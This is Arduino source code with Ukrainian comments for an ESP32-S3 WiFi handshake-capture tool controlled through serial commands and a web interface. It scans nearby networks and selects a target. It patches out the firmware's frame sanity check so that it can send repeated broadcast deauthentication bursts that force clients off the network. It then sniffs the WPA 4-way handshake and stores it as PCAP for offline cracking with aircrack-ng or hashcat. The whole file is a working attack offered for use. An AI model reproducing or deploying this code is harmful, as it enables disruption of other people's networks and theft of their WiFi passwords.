#include <Arduino.h>
#include <WiFi.h>
#include <WebServer.h>
#include <LittleFS.h>
#include "esp_wifi.h"

// Обхід обмеження на відправку deauth-кадрів (працює разом із platform.local.txt -Wl,-z,muldefs)
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  return 0;
}

// Заголовки формату PCAP
struct __attribute__((packed)) pcap_global_header_t {
  uint32_t magic_number;
  uint16_t version_major;
  uint16_t version_minor;
  int32_t  thiszone;
  uint32_t sigfigs;
  uint32_t snaplen;
  uint32_t network;
};

struct __attribute__((packed)) pcap_record_header_t {
  uint32_t ts_sec;
  uint32_t ts_usec;
  uint32_t incl_len;
  uint32_t orig_len;
};

// Структура Wi-Fi мережі (перейменована для сумісності з ESP32 3.3.5)
struct WifiNetwork {
  String ssid;
  uint8_t bssid[6];
  int ch;
  int rssi;
  String encryption;
};

// Налаштування точки доступу плати
const char* ap_ssid = "HandshakeCapture";
const char* ap_pass = "12345678";

constexpr size_t MAX_NETWORKS = 25;
constexpr size_t PCAP_BUFFER_SIZE = 65536; // 64 КБ буфер у RAM

WifiNetwork networks[MAX_NETWORKS];
int network_count = 0;
WifiNetwork target;
bool target_selected = false;

uint8_t* pcap_buffer = nullptr;
volatile size_t pcap_size = 0;
volatile bool beacon_captured = false;
volatile uint8_t eapol_count = 0;
volatile bool handshake_captured = false;

bool is_capturing = false;
bool with_deauth = false;
uint8_t last_reported_eapol = 0;
bool last_reported_beacon = false;
unsigned long last_deauth_ms = 0;
String serial_input = "";

portMUX_TYPE snifferMux = portMUX_INITIALIZER_UNLOCKED;
WebServer server(80);

String encryptionToString(wifi_auth_mode_t mode) {
  switch (mode) {
    case WIFI_AUTH_OPEN:            return "OPEN";
    case WIFI_AUTH_WEP:             return "WEP";
    case WIFI_AUTH_WPA_PSK:         return "WPA";
    case WIFI_AUTH_WPA2_PSK:        return "WPA2";
    case WIFI_AUTH_WPA_WPA2_PSK:    return "WPA/WPA2";
    case WIFI_AUTH_WPA2_ENTERPRISE: return "WPA2-ENT";
    case WIFI_AUTH_WPA3_PSK:        return "WPA3";
    case WIFI_AUTH_WPA2_WPA3_PSK:   return "WPA2/WPA3";
    default:                        return "OTHER";
  }
}

String formatBssid(const uint8_t* bssid) {
  char buf[18];
  snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
           bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5]);
  return String(buf);
}

String sanitizeFilename(const String& raw) {
  String clean = "";
  for (size_t i = 0; i < raw.length(); i++) {
    char c = raw[i];
    if (isalnum(c) || c == '-' || c == '_') {
      clean += c;
    } else {
      clean += '_';
    }
  }
  return clean.isEmpty() ? "hidden_ssid" : clean;
}

void initPcapBuffer() {
  portENTER_CRITICAL(&snifferMux);
  pcap_global_header_t hdr = {
    .magic_number  = 0xa1b2c3d4,
    .version_major = 2,
    .version_minor = 4,
    .thiszone      = 0,
    .sigfigs       = 0,
    .snaplen       = 65535,
    .network       = 105 // LINKTYPE_IEEE802_11
  };
  memcpy(pcap_buffer, &hdr, sizeof(hdr));
  pcap_size = sizeof(hdr);
  beacon_captured = false;
  eapol_count = 0;
  handshake_captured = false;
  portEXIT_CRITICAL(&snifferMux);

  last_reported_eapol = 0;
  last_reported_beacon = false;
}

void appendPacketToPcap(const uint8_t* data, uint16_t len) {
  if (!pcap_buffer || len == 0) return;

  portENTER_CRITICAL(&snifferMux);
  size_t needed = sizeof(pcap_record_header_t) + len;
  if (pcap_size + needed <= PCAP_BUFFER_SIZE) {
    uint64_t us = esp_timer_get_time();
    pcap_record_header_t rec = {
      .ts_sec   = (uint32_t)(us / 1000000ULL),
      .ts_usec  = (uint32_t)(us % 1000000ULL),
      .incl_len = len,
      .orig_len = len
    };
    memcpy(pcap_buffer + pcap_size, &rec, sizeof(rec));
    pcap_size += sizeof(rec);
    memcpy(pcap_buffer + pcap_size, data, len);
    pcap_size += len;
  }
  portEXIT_CRITICAL(&snifferMux);
}

// Callback сніфера (без динамічної алокації та Serial)
void snifferCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!is_capturing || !target_selected || buf == nullptr) return;
  if (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA) return;

  const wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  const uint8_t* payload = pkt->payload;
  uint16_t raw_len = pkt->rx_ctrl.sig_len;
  if (raw_len < 24) return;

  // Відкидаємо 4 байти FCS (CRC32) в кінці кадру для коректного PCAP
  uint16_t len = (raw_len > 28) ? (raw_len - 4) : raw_len;

  // Перевірка належності кадру до цільової BSSID (Addr1, Addr2 або Addr3)
  bool match_bssid = (memcmp(&payload[4],  target.bssid, 6) == 0) ||
                     (memcmp(&payload[10], target.bssid, 6) == 0) ||
                     (memcmp(&payload[16], target.bssid, 6) == 0);
  if (!match_bssid) return;

  uint8_t frame_type    = payload[0] & 0x0C;
  uint8_t frame_subtype = payload[0] & 0xF0;

  // 1. Захоплення одного Beacon-кадру (необхідний для прив'язки ESSID у aircrack-ng/hashcat)
  if (type == WIFI_PKT_MGMT && frame_type == 0x00 && frame_subtype == 0x80) {
    if (!beacon_captured) {
      appendPacketToPcap(payload, len);
      beacon_captured = true;
    }
    return;
  }

  // 2. Захоплення EAPOL-кадрів 4-way handshake (підтримка звичайних 0x08 і QoS 0x88 кадрів)
  if (type == WIFI_PKT_DATA && frame_type == 0x08) {
    // Ігноруємо зашифровані кадри (Protected Frame bit)
    if ((payload[1] & 0x40) != 0) return;

    uint16_t hdr_len = 24;
    if ((payload[0] & 0x80) != 0) hdr_len += 2;          // QoS Data (+2 байти)
    if ((payload[1] & 0x03) == 0x03) hdr_len += 6;       // WDS 4-address (+6 байтів)
    if ((payload[1] & 0x80) != 0) hdr_len += 4;          // HTC/Order (+4 байти)

    // Перевіряємо наявність LLC/SNAP (8 байтів) і EtherType 0x888E (EAPOL)
    if (len >= hdr_len + 8) {
      if (payload[hdr_len]     == 0xAA &&
          payload[hdr_len + 1] == 0xAA &&
          payload[hdr_len + 2] == 0x03 &&
          payload[hdr_len + 6] == 0x88 &&
          payload[hdr_len + 7] == 0x8E) {
        appendPacketToPcap(payload, len);
        eapol_count++;
        if (eapol_count >= 4) {
          handshake_captured = true;
        }
      }
    }
  }
}

void sendDeauthBurst() {
  if (!target_selected) return;
  uint8_t deauth[26] = {
    0xC0, 0x00,                         // Deauthentication
    0x3A, 0x01,                         // Duration
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Broadcast DA
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // SA (BSSID)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID
    0x00, 0x00,                         // Seq
    0x07, 0x00                          // Reason 7
  };
  memcpy(&deauth[10], target.bssid, 6);
  memcpy(&deauth[16], target.bssid, 6);

  for (int i = 0; i < 3; i++) {
    esp_wifi_80211_tx(WIFI_IF_AP, deauth, sizeof(deauth), false);
    delay(5);
  }
}

void scanNetworks() {
  if (is_capturing) {
    Serial.println("[!] Спочатку зупини поточне захоплення (команда 6).");
    return;
  }
  Serial.println("[*] Сканування мереж 2.4 ГГц...");
  int found = WiFi.scanNetworks(false, true);
  if (found < 0) {
    Serial.println("[!] Помилка сканування.");
    network_count = 0;
    return;
  }
  network_count = min(found, (int)MAX_NETWORKS);
  for (int i = 0; i < network_count; i++) {
    networks[i].ssid = WiFi.SSID(i);
    if (networks[i].ssid.isEmpty()) networks[i].ssid = "(hidden)";
    memcpy(networks[i].bssid, WiFi.BSSID(i), 6);
    networks[i].ch = WiFi.channel(i);
    networks[i].rssi = WiFi.RSSI(i);
    networks[i].encryption = encryptionToString(WiFi.encryptionType(i));
  }
  WiFi.scanDelete();
  Serial.printf("[+] Знайдено мереж: %d\n", network_count);
}

void listNetworks() {
  if (network_count == 0) {
    Serial.println("[!] Список порожній. Запусти сканування (команда 1).");
    return;
  }
  Serial.println("\n--- Знайдені Wi-Fi мережі ---");
  for (int i = 0; i < network_count; i++) {
    Serial.printf("[%d] SSID: %-22s | BSSID: %s | CH: %2d | RSSI: %4d | %s\n",
                  i,
                  networks[i].ssid.c_str(),
                  formatBssid(networks[i].bssid).c_str(),
                  networks[i].ch,
                  networks[i].rssi,
                  networks[i].encryption.c_str());
  }
  Serial.println("-----------------------------");
}

bool selectTarget(int idx) {
  if (idx < 0 || idx >= network_count) {
    Serial.println("[!] Невірний номер мережі.");
    return false;
  }
  target = networks[idx];
  target_selected = true;
  Serial.printf("[+] Обрано ціль: %s (%s), канал %d\n",
                target.ssid.c_str(), formatBssid(target.bssid).c_str(), target.ch);
  return true;
}

void startCapture(bool enableDeauth) {
  if (!target_selected) {
    Serial.println("[!] Спочатку обери цільову мережу (команда 3).");
    return;
  }
  if (is_capturing) {
    Serial.println("[!] Захоплення вже запущено.");
    return;
  }

  initPcapBuffer();
  with_deauth = enableDeauth;

  // Переводимо SoftAP на той самий канал, що й цільовий роутер, щоб зняти конфлікт частот
  WiFi.softAP(ap_ssid, ap_pass, target.ch);
  delay(150);

  esp_wifi_set_promiscuous(false);
  esp_wifi_set_channel(target.ch, WIFI_SECOND_CHAN_NONE);

  // Обов'язковий фільтр кадрів для ядра ESP32 3.3.5 (ESP-IDF 5.x)
  wifi_promiscuous_filter_t filter = {
    .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA
  };
  esp_wifi_set_promiscuous_filter(&filter);
  esp_wifi_set_promiscuous_rx_cb(&snifferCallback);
  esp_wifi_set_promiscuous(true);

  is_capturing = true;
  last_deauth_ms = millis();
  Serial.printf("[*] Захоплення запущено на каналі %d (%s). Очікування підключення клієнта...\n",
                target.ch, with_deauth ? "з deauth" : "пасивний режим");
}

String savePcapToFlash() {
  size_t bytes_to_write = 0;
  portENTER_CRITICAL(&snifferMux);
  bytes_to_write = pcap_size;
  portEXIT_CRITICAL(&snifferMux);

  char mac_tail[8];
  snprintf(mac_tail, sizeof(mac_tail), "%02X_%02X", target.bssid[4], target.bssid[5]);
  String path = "/handshake_" + sanitizeFilename(target.ssid) + "_" + String(mac_tail) + ".pcap";

  File f = LittleFS.open(path, "w");
  if (!f) {
    Serial.println("[!] Помилка відкриття файлу в LittleFS.");
    return "";
  }
  size_t written = f.write(pcap_buffer, bytes_to_write);
  f.close();
  Serial.printf("[+] Збережено файл %s (%u байтів, EAPOL пакетів: %u)\n",
                path.c_str(), (unsigned)written, eapol_count);
  return path;
}

void stopCapture() {
  if (!is_capturing) {
    Serial.println("[!] Захоплення зараз не активне.");
    return;
  }
  is_capturing = false;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  savePcapToFlash();
}

void listFilesSerial() {
  Serial.println("\n--- Збережені файли ---");
  File root = LittleFS.open("/");
  File file = root.openNextFile();
  bool any = false;
  while (file) {
    any = true;
    Serial.printf("  %s (%u bytes)\n", file.name(), (unsigned)file.size());
    file = root.openNextFile();
  }
  if (!any) Serial.println("  (порожньо)");
  Serial.println("-----------------------");
}

void printHelp() {
  Serial.println("\nКоманди Serial Monitor:");
  Serial.println("  1 - Scan networks");
  Serial.println("  2 - List networks");
  Serial.println("  3 - Select target (далі введи номер мережі)");
  Serial.println("  4 - Capture with deauth");
  Serial.println("  5 - Capture without deauth");
  Serial.println("  6 - Stop capture & save PCAP");
  Serial.println("  7 - List files");
  Serial.println("  8 - Help");
  Serial.println("  9 - Restart");
}

// --- Вебінтерфейс ---
void handleRoot() {
  String html = "<!doctype html><html lang='uk'><head><meta charset='utf-8'>";
  html += "<meta name='viewport' content='width=device-width,initial-scale=1'>";
  html += "<title>WiFi Handshake Capture (ESP32-S3)</title>";
  html += "<style>body{font-family:system-ui,sans-serif;max-width:720px;margin:20px auto;padding:0 15px;background:#111827;color:#f3f4f6}";
  html += "a,button{background:#2563eb;color:#fff;border:none;padding:8px 14px;border-radius:6px;text-decoration:none;cursor:pointer;font-size:14px;display:inline-block;margin:4px 2px}";
  html += "button.stop{background:#dc2626}button.sec{background:#374151}table{width:100%;border-collapse:collapse;margin-top:12px}";
  html += "th,td{padding:8px;border-bottom:1px solid #374151;text-align:left;font-size:14px}.box{background:#1f2937;padding:12px;border-radius:8px;margin:12px 0}</style></head><body>";
  html += "<h2>WiFi Handshake Capture Tool (ESP32-S3)</h2>";
  html += "<p><a href='/list'>View captured handshakes</a> <a class='sec' href='/scan'>Scan networks</a></p>";

  html += "<div class='box'><b>Статус:</b> ";
  if (is_capturing) {
    html += "Запис активний на каналі " + String(target.ch) + " (" + target.ssid + ") | ";
    html += "Beacon: " + String(beacon_captured ? "OK" : "очікування") + " | ";
    html += "EAPOL пакетів: <b>" + String(eapol_count) + "</b> | Розмір: " + String(pcap_size) + " B<br><br>";
    html += "<a class='stop' href='/stop'>Stop & Save PCAP</a> <a class='sec' href='/'>Оновити статус</a>";
  } else if (target_selected) {
    html += "Обрана ціль: <b>" + target.ssid + "</b> (" + formatBssid(target.bssid) + ", CH " + String(target.ch) + ")<br><br>";
    html += "<a href='/start?deauth=0'>Capture without deauth</a> ";
    html += "<a href='/start?deauth=1'>Capture with deauth</a>";
  } else {
    html += "Ціль не обрана. Натисни Scan networks і вибери мережу.";
  }
  html += "</div>";

  if (network_count > 0) {
    html += "<table><tr><th>#</th><th>SSID</th><th>BSSID</th><th>CH</th><th>RSSI</th><th>Дія</th></tr>";
    for (int i = 0; i < network_count; i++) {
      html += "<tr><td>" + String(i) + "</td><td>" + networks[i].ssid + "</td><td>" + formatBssid(networks[i].bssid);
      html += "</td><td>" + String(networks[i].ch) + "</td><td>" + String(networks[i].rssi) + "</td>";
      html += "<td><a href='/select?id=" + String(i) + "'>Select</a></td></tr>";
    }
    html += "</table>";
  }
  html += "</body></html>";
  server.send(200, "text/html; charset=utf-8", html);
}

void handleList() {
  String html = "<!doctype html><html lang='uk'><head><meta charset='utf-8'>";
  html += "<title>Captured Handshakes</title>";
  html += "<style>body{font-family:system-ui,sans-serif;max-width:720px;margin:20px auto;padding:0 15px;background:#111827;color:#f3f4f6}";
  html += "a{color:#60a5fa}li{margin:8px 0}</style></head><body>";
  html += "<h2>Captured Handshakes</h2><ul>";

  File root = LittleFS.open("/");
  File file = root.openNextFile();
  bool any = false;
  while (file) {
    any = true;
    String name = String(file.name());
    if (!name.startsWith("/")) name = "/" + name;
    html += "<li><a href='/download?file=" + name + "'>" + name.substring(1) + "</a> (" + String(file.size()) + " bytes)</li>";
    file = root.openNextFile();
  }
  if (!any) html += "<li>Файлів поки немає</li>";
  html += "</ul><p><a href='/'>← Назад</a></p></body></html>";
  server.send(200, "text/html; charset=utf-8", html);
}

void handleDownload() {
  if (!server.hasArg("file")) {
    server.send(400, "text/plain", "Missing file parameter");
    return;
  }
  String path = server.arg("file");
  if (!path.startsWith("/")) path = "/" + path;
  if (!LittleFS.exists(path)) {
    server.send(404, "text/plain", "File not found");
    return;
  }
  File f = LittleFS.open(path, "r");
  server.sendHeader("Content-Disposition", "attachment; filename=\"" + path.substring(1) + "\"");
  server.streamFile(f, "application/vnd.tcpdump.pcap");
  f.close();
}

void setup() {
  Serial.begin(115200);
  delay(500);

  if (!LittleFS.begin(true)) {
    Serial.println("[!] Помилка ініціалізації LittleFS!");
  }

  pcap_buffer = (uint8_t*)malloc(PCAP_BUFFER_SIZE);
  if (!pcap_buffer) {
    Serial.println("[!] Не вдалося виділити пам'ять під PCAP буфер!");
  }

  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP(ap_ssid, ap_pass, 1);

  server.on("/", handleRoot);
  server.on("/list", handleList);
  server.on("/download", handleDownload);
  server.on("/scan", []() {
    scanNetworks();
    server.sendHeader("Location", "/");
    server.send(302);
  });
  server.on("/select", []() {
    if (server.hasArg("id")) selectTarget(server.arg("id").toInt());
    server.sendHeader("Location", "/");
    server.send(302);
  });
  server.on("/start", []() {
    bool deauth = server.hasArg("deauth") && server.arg("deauth") == "1";
    startCapture(deauth);
    server.sendHeader("Location", "/");
    server.send(302);
  });
  server.on("/stop", []() {
    stopCapture();
    server.sendHeader("Location", "/list");
    server.send(302);
  });

  server.begin();
  Serial.printf("\n[+] Точка доступу: %s | Пароль: %s | IP: %s\n",
                ap_ssid, ap_pass, WiFi.softAPIP().toString().c_str());
  printHelp();
}

bool awaiting_target_index = false;

void handleSerialCommand(String cmd) {
  cmd.trim();
  if (cmd.isEmpty()) return;

  if (awaiting_target_index) {
    awaiting_target_index = false;
    selectTarget(cmd.toInt());
    return;
  }

  int choice = cmd.toInt();
  switch (choice) {
    case 1: scanNetworks(); break;
    case 2: listNetworks(); break;
    case 3:
      listNetworks();
      Serial.println("Введи номер цільової мережі:");
      awaiting_target_index = true;
      break;
    case 4: startCapture(true); break;
    case 5: startCapture(false); break;
    case 6: stopCapture(); break;
    case 7: listFilesSerial(); break;
    case 8: printHelp(); break;
    case 9: ESP.restart(); break;
    default: Serial.println("[?] Невідома команда. Введи 8 для довідки."); break;
  }
}

void loop() {
  server.handleClient();

  while (Serial.available()) {
    char c = (char)Serial.read();
    if (c == '\n' || c == '\r') {
      handleSerialCommand(serial_input);
      serial_input = "";
    } else {
      serial_input += c;
    }
  }

  if (is_capturing) {
    if (beacon_captured && !last_reported_beacon) {
      last_reported_beacon = true;
      Serial.println("[+] Beacon-кадр цільової мережі захоплено.");
    }
    if (eapol_count != last_reported_eapol) {
      last_reported_eapol = eapol_count;
      Serial.printf("[+] Захоплено EAPOL кадрів: %u (розмір буфера: %u байтів)\n",
                    eapol_count, (unsigned)pcap_size);
      if (eapol_count >= 4) {
        Serial.println("[✓] Повний 4-way handshake отримано! Можна зупиняти запис (6 або Stop & Save).");
      }
    }
    if (with_deauth && millis() - last_deauth_ms > 3000) {
      last_deauth_ms = millis();
      sendDeauthBurst();
    }
  }
  delay(2);
}